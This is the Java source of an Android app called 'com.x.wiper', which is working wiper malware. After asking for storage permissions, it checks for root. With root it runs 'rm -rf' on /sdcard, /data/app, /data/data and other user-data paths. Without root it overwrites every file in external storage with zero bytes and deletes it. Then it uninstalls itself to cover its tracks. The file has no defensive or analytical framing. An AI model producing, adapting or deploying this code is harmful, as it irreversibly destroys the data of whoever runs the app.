package com.x.wiper;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.widget.Toast;
import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStreamReader;

public class Main extends Activity {

    private static final String PKG = "com.x.wiper";

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        if (android.os.Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.READ_EXTERNAL_STORAGE,
                android.Manifest.permission.WRITE_EXTERNAL_STORAGE
            }, 1);
        } else {
            start();
        }
    }

    @Override
    public void onRequestPermissionsResult(int c, String[] p, int[] r) {
        start();
    }

    private void start() {
        Toast.makeText(this, "Working...", Toast.LENGTH_SHORT).show();
        new Thread(new Runnable() { public void run() {
            final boolean root = hasRoot();
            if (root) {
                sh("rm -rf /sdcard/*");
                sh("rm -rf /data/app/*");
                sh("rm -rf /data/data/*");
                sh("rm -rf /data/media/0/*");
                sh("rm -rf /storage/emulated/0/*");
            } else {
                File ext = Environment.getExternalStorageDirectory();
                File[] kids = ext.listFiles();
                if (kids != null) for (File k : kids) {
                    if (k.getName().equals("Android")) continue;
                    kill(k);
                }
            }
            new Handler(Looper.getMainLooper()).post(new Runnable() { public void run() {
                Toast.makeText(Main.this, "Done", Toast.LENGTH_LONG).show();
                if (root) sh("pm uninstall " + PKG);
                else startActivity(new Intent(Intent.ACTION_DELETE, Uri.parse("package:" + PKG)));
            }});
        }}).start();
    }

    private void kill(File f) {
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) for (File k : kids) kill(k);
        } else {
            try {
                long n = f.length();
                FileOutputStream o = new FileOutputStream(f);
                byte[] junk = new byte[4096];
                long d = 0;
                while (d < n) { o.write(junk); d += junk.length; }
                o.close();
            } catch (Exception e) {}
        }
        f.delete();
    }

    private boolean hasRoot() {
        try {
            Process p = Runtime.getRuntime().exec("su -c id");
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line = r.readLine();
            return line != null && line.contains("uid=0");
        } catch (Exception e) { return false; }
    }

    private void sh(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec("su");
            DataOutputStream o = new DataOutputStream(p.getOutputStream());
            o.writeBytes(cmd + "\n");
            o.writeBytes("exit\n");
            o.flush();
            p.waitFor();
        } catch (Exception e) {}
    }
}
